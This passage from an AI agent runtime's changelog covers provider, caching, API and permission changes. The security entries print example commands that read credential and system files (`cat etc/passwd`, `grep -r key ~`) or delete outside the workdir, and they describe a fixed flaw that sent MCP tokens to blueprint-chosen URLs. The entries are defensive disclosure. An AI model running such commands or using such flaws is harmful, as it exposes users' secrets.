  `[providers] fallback_order` entry that is not `provider/model`, was logged each time the
  setting was asked for: every two seconds for the first two, at every stage for the third. Each
  is now said once, when `config.toml` is loaded, beside the unread-key warning.
- Saving the config no longer writes down what came from the environment. Loading fills a
  provider key, a host (`OPENAI_BASE_URL` and the rest), Bedrock's region and Ollama's address
  from their variables when the file leaves them unset, and every command that edits the config
  (`lev mcp add`, `lev providers`, `lev setup`, `lev update`, the config API) then saved all of
  it, so a key kept in the environment ended up in `config.toml`, or in the OS keychain under
  `credential_store = "keychain"`. A save now leaves those out unless they were changed after
  the load. `lev setup` shows such a key as coming from the environment, and `lev auth migrate`
  no longer moves it.
- `lev rage` scrubs the xAI and Meta API keys and the values of `[providers] xai_headers` and
  `meta_headers` from the logs and run files in the bundle it writes. The copy of
  `config.toml` was always scrubbed by key name, but a log line that echoed one of those
  values went into the bundle as it was: the list of secret values to look for had stopped at
  the providers that existed when it was written. It now reads the same provider table the
  loader does.

### Added

- A failed run says which kind of failure ended it, in a field a caller can match (#1136). Until
  now the only way to tell one failure from another was to read its sentence, whose wording is
  free to change. `error_kind` sits beside `error` on a run (`GET /api/runs`, `GET /api/runs/{id}`
  and its `/result`), on the `agent_completed` event and webhook, and on a `not_running`
  row of `lev ps --all --json`; GraphQL has `errorKind` on `Run` (with a filter), `RunState`,
  `StatusChangeOutput` and `RunCompletedEvent`, and an `on_error` hook reads it as
  `ctx.error_kind`. It is one of `no-media`, `wrong-media`, `cut-off-tool-call`,
  `provider-failure`, `context-overflow`, `workspace-lost`, `wedged`, `routing-failed`,
  `routing-unmatched`, `stage-entry-failed`, `workers-failed`, `gate-unsatisfied`, `dead-end`,
  `final-output-missing`, `hook`, `checkpoint-unanswered`, `journal-unwritable`,
  `internal-error`, `run-file-unreadable` and `start-refused`, and `null` on a run that did not
  fail or that failed before kinds were kept. The `[no-media]` tag at the head of that failure's
  text stays. `leviath_runtime::AgentStatus::Error` gains a `kind` field, and
  `AgentStatus::failed` builds one.
- `leviath-runtime`: a program that embeds the runtime can check a run against the user's tool
  permissions before it spawns it. The daemon refuses a spawn whose validator tool would have to
  ask, and that rule and the permission layers it is decided by lived in `lev`, so an embedder's
  own check (`resolve::check`) passed a graph the daemon then refused: an MCP validator tool
  the graph marks `allow`, which a graph cannot allow by itself. The rule and the policy are now
  in the new `leviath_runtime::tool_policy`, with the safe list (the shipped one and which of
  the user's, the per-agent and the graph's own entries count for a run), and the daemon calls
  them from there. `resolve::check_with_permissions(&request, &env, &permissions)` resolves a
  request and then gives the refusal the daemon would, with the same path, message and hint;
  `tool_policy::check_validator_tools` does the same for a `RunSpec`. `ToolPermissions` holds the
  user's `[tool_permissions]`, `[agent_tool_permissions.<name>]`, `[safe_commands]`,
  `[agent_safe_commands.<name>]` and the `[security]` switches `allow_blueprint_permissions` and
  `allow_blueprint_safe_commands`, and `user_creds::load_tool_permissions` reads them from
  `config.toml`. The check decides from those, the graph and the launch, so a validator tool on
  the safe list passes as it does on the daemon. It does not see a named yolo profile, what a
  shell line does, or the write limits; the embedding docs say what that means for the answer
  (#1109).
- `leviath-providers`: a failed call says whether its request was sent.
  `ProviderError::request_sent()` answers `Some(false)` when nothing went out (refused on this
  machine, or no connection to send on), `Some(true)` when a request was written to an open
  connection, and `None` when the error cannot say. A caller that keeps its own account of spend
  can use it to tell a call the provider never heard of from one it may have charged for, which
  the variant and the `FailureKind` did not settle: a timeout is a connect that never finished
  or a reply that never came, and both were `[timeout]`. Where the variant and the kind leave it
  open, the answer rides at the head of the message as `[sent]`, `[not-sent]` or
  `[sent-unknown]`, after the kind's label, so it survives a provider script and every layer that
  passes strings. `FailureKind::request_sent()` says what a kind settles alone, and
  `after_send()`, `before_send()` and `ProviderError::unsent(message)` let a caller that builds
  its own errors say it too. What changes with it (#1108):
  - A call that makes several requests says "sent" once any of them went out: a poll or a
    download behind a submitted job (Meshy, and the video routes of OpenAI, xAI, Google and
    OpenRouter), a request sent again without a refused temperature, `max_tokens` or reasoning
    effort, and one sent again after a sign-in token was refreshed. The step that failed may
    never have connected.
  - A request refused before sending is no longer an `InvalidResponse`. A media model handed no
    prompt, no audio or no mesh, a Meshy operation that does not exist, and a length, size or
    format that does not read are `ProviderError::Other` with `[not-sent]`, so they stop being
    recorded as `malformed-response`.
  - A script provider's errors answer from what its HTTP calls did, with nothing for the script
    to add (see the Rhai providers page). A transport error the host hands a script opens with
    `[sent]` or `[not-sent]` when the host knows.
  - **Breaking, library.** `ProviderError::TokenLimitExceeded` gains a `sent: bool` field:
    `false` from the window guard, `true` when a provider answered the overflow itself, as
    Ollama does.
  - Still `None`: a deadline that fired with nothing in the error to show whether the connection
    was up (measured: the error for a connect still under way is the same as the one for a
    provider that took the request and never answered), the dispatch layer's own job, title and
    compaction deadlines, and an error a script threw after a request the host could not place.
- `leviath-providers`: `TokenUsage::merged(self, chunk)` adds one usage chunk of a streamed call
  onto the running total, by the rule `collect_stream` folds a stream's usage with (counts add
  and saturate, the reported total is reconciled against the parts, a reported cost replaces).
  It was private, so a caller pricing a stream it reads itself had to copy it. No behaviour
  change.
- Streams now carry the model's thinking text (`StreamChunk::reasoning_delta`) beyond the
  Responses protocol: OpenRouter and other chat-completions routes (`reasoning`,
  `reasoning_content`, and the text and summary blocks of `reasoning_details`; encrypted blocks are
  never shown), Anthropic (`thinking_delta`), and Gemini (thought summaries, which are now
  requested whenever a `thinking_level` is set and are kept out of the answer text).
- OpenRouter keeps a model's reasoning across a tool call: the `reasoning_details` a reply
  carries (streamed, audio or buffered; fragments merged by `type`, `index` and `id`, and a null
  never erasing text or a signature) are sealed once, at the end of the stream, to the model the
  reply says answered, and sent back unmodified on the assistant message of the turn. They go
  back only to a request that names that same concrete model (a `:variant` suffix aside), never
  to `openrouter/auto` or a request with a `models` list. Gemini's thought signature, which
  OpenRouter delivers as an encrypted block, is carried this way.
- A buffered reply carries `reasoning_summary` as a stream does: from OpenRouter and the
  openai-compat routes, and from Anthropic's thinking blocks.
- The `codex` provider serves the gpt-6 family (`gpt-6.1-sol`, `gpt-6.1-terra`, `gpt-6-sol`,
  `gpt-6-astra`, `gpt-6-luna`) and reads the route's own `/models` listing for the signed-in
  account, falling back to the compiled catalog when it does not answer. `gpt-5.5` is no longer
  offered on Plus, where the route now refuses it.

- An embedding host can read the user's provider credentials the way `lev` does:
  `leviath_runtime::load_user_creds` reads `config.toml`, fills unset keys from the
  environment and, under `credential_store = "keychain"`, the OS store, and returns the
  `ProviderCreds` list `build_provider_registry` takes, the `ModelDefaults` a stage
  resolves against, and where each key came from. The host chooses the data directory
  and whether the environment and the keychain are read; the keychain is asked only for
  keys still missing. `[model_providers]` endpoints (`kind = "openai-compatible"` and
  `"openai"`) are registered under their own names and the retention words on every
  entry are read; an entry that cannot work fails the load, and a script entry is left
  to the host. A key that changed name is read under its new one and named in the
  warnings. `lev` builds its own providers through the same code: `UserSettings`,
  `ProviderConfig`, `ModelProviderConfig`, `provider_creds`, `model_defaults` and
  `retention_settings` in `leviath_runtime::user_creds` are public, and
  `KEYED_PROVIDERS` is the one table of keyed providers and their variables, looked up
  by name. A host that writes settings back can leave out what the environment supplied:
  `UserSettings::fill_from_env` returns what it filled and `without_env_fill` takes it
  back out, and `env_names` lists the variables that count. The stage resolver's ranked list (`resolve_stage_candidates_for`,
  `resolve_stage_candidates_named`, `Candidate`) and `with_effort` are public too, so a
  host can rank models as a stage does.

- A provider script can call an API that answers with raw audio or image bytes:
  `http_get_bytes(url [, headers])` and `http_post_bytes(url, body [, headers])` return
  `#{ mime_type, bytes }` with the body as a blob, and a `parts` entry whose `bytes` is a
  blob becomes the output part. A blob there used to fail the whole result, and the
  script engine's 50 000-element array ceiling, which Rhai applies to blobs, refused any
  real file; it now matches the tool-script engine's 32 MiB.

- Meta's Muse Wonder (`muse-wonder-1.0`) has its own window, price and input types:
  1 048 576 tokens, $4 in and $20 out per million, text, images, video, audio and
  PDFs. It reported 128K and no price, so calls over 128K were refused. `muse-wonder-1.0`
  also finds OpenRouter's `meta/muse-wonder`, and a bare `muse-wonder` or `muse-spark`
  means the newest version Meta lists. `cargo xtask prices` now reads OpenRouter's
  Wonder row.

- A stage may set `prompt_regions = ["brief"]`: for a model that takes its
  prompt from text (an image, video or speech model), the prompt is exactly
  those regions' text, in that order, instead of every region the stage shows.
- The same tool calls with the same results three batches in a row draw a
  nudge to stop; repeating them again ends the stage, down its `stuck` edge if
  it has one, else as a `max_iterations` stage. Polling and fan-out tools, tools
  that change files, and any differing batch start the count again. A loop that
  goes round counts too: batches that only repeat calls already answered the same
  way twice in the stage, three in a row, even when each batch differs from the
  one before it (`list_dir .`, `read_file README.md`, `list_dir .`, ...).
- A `gpt-audio` stage whose declared output includes `audio/*` is sent to Chat
  Completions with `modalities` and `audio` set, and the audio that comes back
  becomes an output part (`voice` and `audio_format` parameters).
- GraphQL: a script tool and the script it is lead to each other. A tool is
  called by what its `@tool` line declares and a script is filed under its
  file's name, and nothing joined the two. `ScriptToolOutput.script` is the
  script, `ScriptOutput.tool` is the tool the file offers (null when it offers
  none), `SkippedToolOutput.takenBy` is the tool that has a skipped file's
  name, and `BundledToolOutput.script` is the installed global copy.
- GraphQL: `YoloProfileOutput.decide` no longer needs `kind`. Left off, the
  server works out where the tool comes from the way dispatch does.
- GraphQL: `ToolExecutionOutput.definition` is the tool as the run's stage was
  given it, read from the run file: the description and argument schema the
  model had when it made the call, and a script tool's code digest. An
  execution named its tool and nothing else, so what the model had been told
  about it could only be looked up against the machine as it is now.
- GraphQL: an update job can be polled for what its last frame says.
  `UpdateJobOutput` gains `restartRequired`, `startedAt` and `finishedAt`.
  Whether an update left a newer binary on disk reached a client only on the
  `UpdateFinishedEvent` frame, so one that polled never learned to restart.
- GraphQL: `RunExportOutput` gains `startedAt`, `expiresAt` (when the file and
  its record stop being kept) and `downloadUrlExpiresAt` (when the signed link
  stops working).

### Fixed

- OpenRouter looks a bare model name (`claude-sonnet-5.5`) up in its listing, so routing, rates,
  limits, modalities and cache markers all describe one model. An exact id wins; of several ids
  sharing a last segment the smallest is taken, so the answer no longer depends on map order.
- `lev yolo test`, `POST /api/yolo/test` and GraphQL `decide` judged a global
  script tool as an MCP server's tool when no kind was given, so an `@scripts`
  rule missed it and an `@mcp` rule caught it. With no kind, a name the global
  tools directory holds a script for is now a script. A script only one
  blueprint carries still needs `--kind script`, since the question does not
  say which blueprint.
- GraphQL descriptions that said something untrue, or left a rule out, are
  corrected. `RunOutput.updatedAt` read "last state change": it is when the
  record was last written, which the 30-second heartbeat moves on a stuck run
  too, and `lastProgressAt` is the one to age a run against. `Decimal` read
  "an exact decimal": it is the daemon's `f64` in its shortest round-tripping
  form. Every `first` argument now states its listing's cap, where it said
  only that there was one. `MimeRowOutput.check` says what an empty string
  means, and `StageOutput.availableTools` names the field that lists the
  machine's tools.
- Under the default `shell_env = "filtered"`, every git command in a shell tool
  failed with `missing config key GIT_CONFIG_KEY_0` when the daemon's
  environment carried git's `GIT_CONFIG_COUNT` / `GIT_CONFIG_KEY_n` /
  `GIT_CONFIG_VALUE_n` set (which `actions/checkout` leaves behind): the bare
  `KEY` hint withheld `KEY_n` and let `COUNT` and `VALUE_n` through, and git
  reads the three as one set. Under `filtered` and `strict` a shell child no
  longer gets a half set: the set is withheld together rather than `KEY_n`
  exempted, since on a GitHub Actions runner `VALUE_n` is the `http.extraheader`
  carrying the repository token. It passes only when `allow_env_vars` lists
  every `GIT_CONFIG_KEY_n` and `GIT_CONFIG_VALUE_n`. `custom` and `inherit`
  apply no set rule. This covers shell children only: `environment_info`, a
  Rhai `env_var` read and MCP header resolution still treat `VALUE_n` as an
  ordinary name.
- A full region evicts in chunks, and a re-read replaces its earlier copy, so the prompt
  cache survives a region at its cap. A region that rolls its oldest entries off to admit a
  write (temporary, clearable, a sliding window over its token budget, a compacting region
  with no compaction model) freed one write's worth and was full again on the next, so the
  prompt was rewritten from that entry on every call: a `codebase` region at 24K, fed by
  `read_file`, accounted for 245K of a review stage's 913K uncached tokens. It now drops
  back to `evict_to` of its budget, 0.75 by default, and the writes after that move
  nothing. A tool result routed into a region is filed under its call, so reading a path
  the region already holds leaves one entry: untouched when the output is the same bytes,
  replaced when the file changed. The same files had been read about seven times each
  into a region keeping every copy. `evict_to` is a new region key; `lev validate` refuses
  one outside 0 to 1, and `evict_to = 1.0` is the old one-entry-per-write behaviour.
- The shell tool's workdir fence judges every write on the line, not only its redirects.
  The path operands of `rm`, `rmdir`, `mkdir`, `touch`, `truncate`, `tee`, `mv`, the
  destination of `cp`, `ln` and `install`, `dd of=`, and the repository `git -C`, `init`,
  `clone` and `worktree` write to are held to the working directory and to the stage's
  write paths like a redirect, from every directory a `cd` on the line may have moved to.
  A write the fence cannot place (after a `cd` it does not follow, to a variable or
  substitution, to `~user`, through a glob or brace list that could climb) is refused
  instead of being left to the write policy, which an autonomous run answers yes: a coder
  ran `cd /tmp && rm -rf uidtest && mkdir uidtest` and was allowed. A redirect to `~/...`
  is now judged at the home directory rather than under the workdir.
- A stage that declares output beyond text (`output_routing = { "audio/mpeg" = ... }`,
  or a mime `output` format) starts on a route whose model can produce it. A bare
  model name went to the first provider in `provider_order` listing it, even when
  that route's model is described as producing only text. Such a route is now
  dropped, with a `[model]` line in the run's log; a route nothing describes is
  kept behind the capable ones; and a stage with no route that can produce its
  output is refused at spawn, naming the stage, the routes and the output.
- A bad request saying the route cannot do what was asked ("does not support the
  'audio' modality", `unsupported_parameter`, "No endpoints found that support")
  moves the call to the next route in the stage's list, journaled as
  `route-incapable`, instead of ending the stage. Any other bad request still ends it.
- An OpenRouter request for an audio answer names a voice: `audio.voice` is the
  stage's `voice`, else `alloy` as on the OpenAI provider. Without it OpenAI's
  upstream answered 400 for a missing `audio.voice`.
- Generated audio is typed by its bytes, not by the format Leviath asked for. An
  OpenRouter model asked for `wav` can answer with an MP3, and the part came out
  `audio/wav` over MPEG bytes. OpenRouter's streamed and buffered audio and OpenAI's
  `gpt-audio` replies now read WAV, MP3 (an ID3 tag or a bare MPEG frame), Ogg and
  FLAC off the leading bytes, and fall back to the reply's label, the stage's type or
  the requested format only for bytes none of those match. A `gpt-audio` part's name
  follows (`speech.mp3`).
- A model its provider has retired is no longer offered or retried. OpenAI still
  lists `sora-2` and `sora-2-pro` with a `shutdown_date` of 2026-09-24 and answers
  every call with a 404, which read as "usually a short outage": each call spent its
  retries and pickers kept choosing them. A model whose `shutdown_date` (OpenAI) or
  `expiration_date` (OpenRouter) has passed now leaves `lev models list`, the API
  and GraphQL catalogue and the served catalogue, a stage naming it is refused with
  the date, and a call to it fails at once with `model-retired` ("openai/sora-2 was
  retired by OpenAI on 2026-09-24") and moves to the next route without a retry.
  The compiled media table no longer names the two Sora models. A listed model that
  answers eight 404s in a row (two calls' worth of retries) is given up on until the daemon
  restarts: not retried, not offered an open route, and refused by name.

- The note about tools a stage's history calls and the stage does not offer went in
  Meta's Responses `instructions`, the first bytes of the request, and it differs from
  run to run, so requests sharing a ~10.8K-token stable head never shared a cached
  prefix (the agent creator's plan, review and design stages lost almost all
  cross-run caching). Only the always-cached hints stay in `instructions`; the note
  is now a developer item after the region blocks. OpenRouter's stable head and
  `prompt_cache_key` leave it out too.

- A model OpenRouter's upstream caches by prefix on its own (Meta's Muse models)
  read almost nothing from cache: under 1% of 270K-750K prompt tokens in an agent
  run. Such a model's request now carries a `prompt_cache_key` (the hash of the
  stable head of its system prompt), which keeps it on the upstream that cached
  that head, and the head goes as one system message with the blocks that move
  after it. A measured probe on Muse Spark read 21 745 of 22 256 tokens from
  cache on the second call, at a seventh of the price. A stage's own
  `prompt_cache_key` still wins; Anthropic and Gemini keep their markers.

- A stage whose every `submit_output` was refused by its validator, then ran out
  of turns, said it "never called submit_output". It now says it submitted N times,
  every submission was refused, with the last refusal; a fan-out worker's failure
  says the same. A stage that never submitted keeps the old wording.

- The `conversation` region is sent as the dialogue whatever kind it is
  declared. Declared `compacting` (or `clearable`, `temporary`, ...) it was
  rendered into the system prompt as text, where a turn that called a tool is
  only its (empty) text: the model saw a list of results with no calls behind
  them and no turn of its own, started over on every request, and repeated its
  first call until the stage ran out of iterations. Its kind still decides what
  happens to its old entries.
- An edge's gate is checked when the stage before it was cut off at
  `max_iterations` or ended by the loop guard. It used to be skipped, so a
  stage could run on a region the stage before it never wrote. A failing gate
  routes down the `max_iterations`/`error` edge, else fails the run with the
  gate's message.

### Changed

- For embedders: `ToolVerdict::Ask.keys` and `InteractionRequest::tool_approval` take a
  `leviath_core::interaction::GrantKeys`, which holds what a stage approval and a run approval
  each record. A `ToolService::decide` whose answer does not depend on the scope passes
  `GrantKeys::same(&keys)`. `ToolGrants::granted_for_run` says whether a key is granted for the
  rest of the run, a stage grant not counting.
- A model call whose availability trouble (a 5xx, a 429, "overloaded")
  outlives its retries moves to the next model in the stage's list, as an
  out-of-credits provider already did, rather than ending the stage. Each
  retry logs a WARN naming the provider, the attempt and the wait, and a
  computed wait is spread by up to a fifth so fan-out workers that failed
  together do not retry together. A `Retry-After` is still kept to the
  second. To end the stage instead, list only the one model.
- When a stage runs out of routes, its error names every provider and model
  it was moved off, with why, followed by the one that failed last.

- **Breaking, library.** `leviath_core::RegionEntry` has two new public
  fields, `seq` and `sticky`, and `leviath_runtime::state::EntryState` has
  `sticky`. Code that builds either with a struct literal must set them;
  `seq: 0` and `sticky: false` keep the old meaning. Run files keep their
  layout: an entry that is not sticky is written byte for byte as before.
- **Security.** A stored MCP sign-in is sent only to the server it was
  issued for. It was looked up by server name alone, so a blueprint that
  declared its own HTTP server under the name of one you had signed in to
  was sent your token at a URL of its choosing. A sign-in now records the
  server's URL (scheme, host, port and path), and a server of the same name
  anywhere else connects with no token, with a warning that names the
  server and its URL. A refresh is bound the same way. A sign-in saved by an
  earlier release keeps working for the server your `config.toml` names,
  and is bound to that URL the first time it is used. If you change a
  server's `url` after signing in, run `lev mcp login <name>` again.
- **Breaking, library.** `leviath_mcp::OAuthClient::authorization_header`,
  `authorization_header_with` and `StoredTokenRefresher::new` take a
  `GrantTarget` (name, URL, and the URL your config gives that name) in
  place of the server name.
- A message sent to a finished run (`sendMessage`, `POST
  /api/runs/{id}/message`, `lev msg`) continues it in a new segment, where
  it was refused before. `Run.acceptsMessages` is true for a finished run
  that can be continued. To keep a finished run as it is, fork it with `lev
  run fork` instead.
- **Breaking, library.** `leviath_core::mime::hydrate::sends_natively` and
  `leviath_providers::mime::sends_natively` take the `MimeRegistry`, and
  answer `false` for a type it says is text. Pass the registry the request is
  hydrated with.
- `lev serve` resolves each `--workdir-root` once, at startup, and refuses
  to start when one is not an existing directory. A root used to be
  resolved again on every request, so a root missing at startup and later
  created as a symlink to `/`, or a root swapped for one, opened the whole
  filesystem. Roots are now reported and named in refusals as resolved
  paths. To keep a server starting, create the directory before passing it.

- The bundled `data-analyst` (0.3.3), `researcher` (0.6.4),
  `deep-researcher` (0.6.3) and `wide-researcher` (0.6.3) say to store a
  missing Brave key under `[tool_credentials]` when `web_search` has no
  engine. A key a tool reads from `[tool_credentials]` now wins over a
  daemon environment variable of the same name. To keep reading the
  environment's copy, leave the name out of `[tool_credentials]`.
- `PUT /api/config` answers a field of the wrong type with a 400 that names
  the field and what it takes, and never quotes the value sent. It was a 422
  carrying serde's message, which echoed a provider key sent as a number.
  There is no switch for the old answer; read the field path from the new
  message instead.

- `PUT /api/scripts/{kind}/{name}` and `upsertScript` now replace the file in
  one step, staged beside it and renamed over it, so a run loading the script
  meanwhile never reads a half-written file. A newly created script file is
  owner-only on Unix; an existing one keeps its permissions. To get the old
  permissions on a new file, `chmod` it after the write.

- `leviath-providers`: `InferenceResponse` has a new public field,
  `content_is_reasoning`. Code outside the workspace that builds an
  `InferenceResponse` with a struct literal must set it; `false` keeps the
  old meaning.
- The title call asks an OpenAI reasoning model, a Claude that takes an
  effort, and a Gemini 3 model for the least effort, in the same mapping a
  stage's `effort` uses. It used to send them nothing. To send nothing,
  point `[title] model` at a model that takes no effort.

- Codex's models are now part of the built-in model catalogue. `lev models
  list --all` and `lev models show` list them. Blueprint lint checks and the
  dashboard's new-run form read a `codex/...` model's context window from
  its table row, where they used to skip the model or assume 8192 tokens.
  There is no switch back, since the old figure was a guess; a
  `[model_capabilities]` entry still overrides it.
- An accepted `submit_output` now ends a stage that has nowhere else to go,
  without waiting for a reply with no tool call: a stage no `always` or
  `llm_choice` edge leaves, or the stage a fan-out worker runs. A model that
  calls a tool on every turn used to resubmit until the stage's iteration
  cap, and one such worker held up its whole fan-out. Elsewhere, submitting
  the answer already recorded records nothing again: the model is told its
  answer is in, and the stage moves on after the second repeat. The stage
  leaves through its ordinary transition, so gates, review and required
  regions still apply. A turn in which another call failed, refused before
  it ran or failed when it ran, does not end the stage, so the model sees
  why. Interactive stages are unchanged. There is no switch
  for the old behaviour; a stage that should keep working after it answers
  can call `submit_output` last.
- A region named `shared_intents` is now the region runs in one scope share
  (see Added), so a graph that declares it with any kind but `keyed` is
  refused at spawn, and `context_write` on it always writes the run's own
  key unless the key names another run's record. To keep the old
  behaviour, rename the region.

- `runtime_info` now reports `unattended: false`, and says a person is there
  to answer, in an unattended run whose questions still reach a person: one
  started with `allow_questions`, or under a yolo profile with
  `questions = "ask"`. It reported `true` there before, which told the model
  nobody would answer a question that would in fact wait for one. There is
  no switch back; a run that answers its own questions still reports `true`.
- A stage with `mode = "interactive"` now takes turns with a person. After a
  reply with no tool calls it waits for the next message instead of moving
  on: `waiting_input`, wait reason `awaiting_message` (GraphQL
  `AWAITING_MESSAGE`). A message resumes it in the same stage with its
  conversation intact. It moves on when the model calls the new
  `end_conversation` tool, which the mode grants, when a person ends the
  conversation, or when its idle limit runs out. A waiting run holds no
  model or tool slot and comes back waiting after a daemon restart without a
  new model call. Interactive stages are not nudged by default and always
  accept messages. To keep the old behaviour, where the stage moved on after
  one reply, use `mode = "autonomous"`. The run file layout stays at 4 and
  every existing file reads unchanged. A file that ever recorded a stage
  with `idle_timeout_secs`, or a run waiting for a message, cannot be read
  by an older build for the life of that file; downgrading only hides it,
  nothing is lost.
- `COMPLETE_INTERACTIVE` (REST `complete_interactive`) is deprecated in
  GraphQL and the docs. No run reaches it; a run waiting for a message is
  `WAITING_INPUT` with `AWAITING_MESSAGE`. It is removed in 0.8.0.
- In `lev agent-client`, a prompt to a session whose run has finished starts
  a new run of the session's blueprint, and says so in the turn. A session
  opened with `_leviath/spawn` says the run has finished. A run that is
  cancelled or held is not replaced; the turn says why it took no message. To keep a
  conversation going in one run, give the blueprint an interactive stage.
- A filtered GraphQL `runEvents` subscription now brings a run into scope
  from its spawn frame even when `types` leaves `RUN_SPAWNED` out, so the
  frames it did ask for arrive. There is no switch back: the run's frames
  were dropped before, which no client could have wanted.
- A failed routing call (the "which stage next?" question asked once a stage
  with several edges is done) now fails the run with an error naming the
  routing call, and keeps the stage's finished work. It used to fail the stage
  down its `error` edge, which redid the work and, when the provider refused
  the question every time, looped until the stage's revisits ran out. The call
  is tried `[limits] routing_retry_attempts` times first (default 3, the first
  included), retrying transient failures on the usual schedules. A blueprint
  sets `routing = { retry_attempts = N, on_error = "fail" | "error_edge" }`
  under `[graph]` or on a stage; for the old behaviour, set
  `routing = { on_error = "error_edge" }` under `[graph]`.
- An answer to "which stage next?" that names no stage is asked once more,
  with the stage names alone, before the run guesses. The guess is the same
  as before: the stage's first edge, or the end of the run where the stage
  may end it. It now leaves a `[routing]` line in the stage log and a warning
  in `daemon.log`, as the ask once more does. The second call gets its own
  `routing.retry_attempts` and spends none of the stage's retries. There is
  no switch back to taking the first edge at once; a model that answers
  cleanly never sees the second question.
- `WorldEvent` has two new variants, `OutputSubmitted` and
  `InteractionSettled`, and `ToolCallStarted` has two new fields,
  `arguments` and `arguments_truncated`. An embedder that matches the enum
  exhaustively or builds `ToolCallStarted` itself must add them; one with a
  catch-all arm needs no change.

- The daemon runs in the data directory (`~/.leviath`) however it starts:
  in the background, in the foreground, or under the launchd or systemd
  unit, which now set the working directory. With `load_dotenv` on, the
  daemon reads `~/.leviath/.env` instead of the `.env` wherever it happened
  to be started. To keep a project's keys, copy them into `~/.leviath/.env`
  or export them before the daemon starts. Other commands still read
  `./.env`, but a daemon one of them starts is not handed what it loaded.
  A relative `LEVIATH_HOME`, `LEVIATH_CONFIG_PATH`, `LEVIATH_RUNS_DIR` or
  `LEVIATH_DUMP_REQUEST_DIR` is resolved against the starting command's
  directory; `lev daemon` in the foreground refuses one, so give it an
  absolute path.

- A daemon that `lev` starts in the background no longer inherits
  `LEVIATH_API_TOKEN`, which only `lev serve` reads. Nothing else in its
  environment changes, `PATH` included.

- A command that needs the daemon replaces a running one only when it is
  strictly older: a lower version, or the same version from an earlier
  commit. A rebuild of the same commit, or a build made without git, is left
  running, so a crates.io `lev` and a git-built one no longer restart the
  daemon back and forth. To have a rebuild restart the daemon as before, run
  `lev daemon restart` or pass `--daemon replace`.
- `lev serve` stops cleanly on Ctrl-C and SIGTERM, and on Ctrl-Break or a
  console close on Windows. It stops accepting, closes every `/ws`,
  `/ws/agents/{id}` and `/ws/graphql` socket with 1001 (going away), gives
  requests in flight up to `--shutdown-grace-secs` (default 10) and exits 0.
  The daemon is left running. For the old immediate stop, send SIGKILL.
- On Windows, `lev daemon` now also stops cleanly on Ctrl-Break, the console
  window closing and system shutdown, not only Ctrl-C. It shares the signal
  wait `lev serve` uses. To stop it without a clean shutdown, end the
  process from Task Manager.
- On Windows, a daemon that `lev serve` (or any client) starts leaves the
  starter's job object, so a host's kill-on-close job no longer takes it
  down. Where the job forbids that, the daemon starts inside it and the log
  warns. To keep the daemon in the job, start it yourself inside the job
  first.
- A safe-listed shell command (`DEFAULT_SAFE_SHELL` or `[safe_commands]`)
  now runs without a prompt only when every path it is handed stays inside
  the workdir or a granted `[read_paths]` root. `cat src/main.rs` and
  `git log -- src` still run. `cat /etc/hosts`, `grep -r key ~`,
  `cd / && cat etc/passwd`, `git -C /elsewhere log`, a `$VAR` operand, or a
  symlink pointing outside fall back to the shell's policy, which asks by
  default. The check fails closed: an expansion, a glob or brace list it
  cannot check, a `..` after a symlink, or a `<` redirect on a group counts
  as outside. A `cd` out of the workdir uncovers the rest of the line, and
  command seeds follow the same rule. Such a prompt approves that call only:
  it offers no grant for the stage or the run. New `[safe_commands]
  outside_workdir = "deny"` refuses such a command instead, even under
  `--yolo`, along with any line whose reads cannot be checked (`sh -c`,
  `eval`, an interpreter, `xargs`). A blueprint or stage can set it as the
  `outside_workdir` permission in `tool_permissions`. To read a directory
  outside the workdir without a prompt, grant it under `[read_paths]`.
- `search_files` and `glob` are built-in tool names now, so a Rhai script
  tool of either name is dropped at discovery, as for any built-in. Rename
  the script to keep it.
- The bundled agents (`coder`, `data-analyst`, `deep-researcher`,
  `log-analyzer`, `researcher`, `reviewer`, `wide-researcher`) summarize on
  the same models their light stages list, with no provider named, so their
  summaries follow `default_provider` and `provider_order` rather than always
  going to Anthropic. To keep the old behaviour, copy the agent and set
  `compaction = { model = { provider = "anthropic", model = "claude-sonnet-5-5" } }`.
- A compaction model pinned to a configured provider that says it does not
  carry that model now refuses the run at spawn, with the provider's reason,
  as a stage naming it would. Before, the run started and never summarized
  anything. Name a model the provider carries (`lev models list --provider
  <name>`), or leave the provider off so the user's preference picks one.
- The working directory's own fence on a shell line's redirects now follows
  a plain `cd <dir>` or `pushd <dir>`, and reads `>&word` as a write to
  `word` unless `word` is a descriptor number or `-`. `cd /tmp && echo x > f`
  and `echo x >&/tmp/f` were let through; both are refused now. A relative
  redirect on a line that changes directory any other way (`cd $DIR && make
  > log`, `cd -`, `popd`, a `cd` behind `{` or `command`, `CDPATH`, `.`,
  `source`, `eval`, a program that is an expansion) now asks every time,
  with no grant or safe-list entry covering it; an unattended run still
  lets it through, so an unattended stage needs `write_paths` or a sandbox
  to be protected from it. In a stage with `write_paths` it is refused.
  A dangling symlink in a write's path is refused by every write tool,
  since the write would follow it to wherever it points, and an absolute
  path through another name for the workdir (`/tmp` for `/private/tmp`) is
  accepted as inside it. There is no switch back; to keep such a line from
  prompting, redirect to a path from the workdir instead of after a `cd`.
- **Breaking.** Run files move to binary layout 7: a graph and its stages
  carry `write_paths`, and a run's launch policy the write-path layers it
  inherited. The daemon upgrades layout-6 files at start, the original kept
  as `legacy/run.v6.lvr`; an upgraded run has no write paths, which is what
  it ran under. An older build reads the kept original.
- **Breaking, library.** `RunGraph`, `StageDef` and `LaunchRequest` have
  `write_paths: Vec<String>`, and `LaunchPolicy` has
  `write_paths: Vec<Vec<String>>`, one list per layer.
- **Breaking.** Run files move to binary layout 5: a graph's compaction may
  name several models, or none. The daemon upgrades layout-4 files at start,
  the original kept as `legacy/run.v4.lvr`; the one compaction model of an
  old run becomes its `compaction.model`, so it summarizes where it did.
- **Breaking, library.** `CompactionDef.model` is an `Option` beside a new
  `models` list, and `max_summary_tokens` and `temperature` default to 2000
  and 0.2. `CompactionConfig` holds the resolved `routes` in place of
  `provider` and `model`. `ResolveEnv::compaction_model` is
  `compaction_routes`, which answers with a `CompactionPlan` (the resolved
  routes and the resolver's notes), and `bind::host::compaction_model` is
  `compaction_routes`.
- `lev serve` gives a spawn its own deadline, `--spawn-timeout-secs` or
  `[serve] spawn_timeout_secs`, 330 s by default. It covers `POST /api/runs`,
  `POST /api/runs/validate` and the GraphQL `spawnRun` and `validateSpawn`
  mutations, which no longer answer 408 at `request_timeout_secs`. The
  `/graphql` route picks its deadline by the operation it carries: only one
  asking for spawns alone gets the spawn deadline, and any other still
  answers 408 at the ordinary one. A request body has the ordinary deadline
  to arrive in on every route. A spawn past its own deadline answers 408
  with `spawn_outcome: "unknown"` and its idempotency key (GraphQL: an error
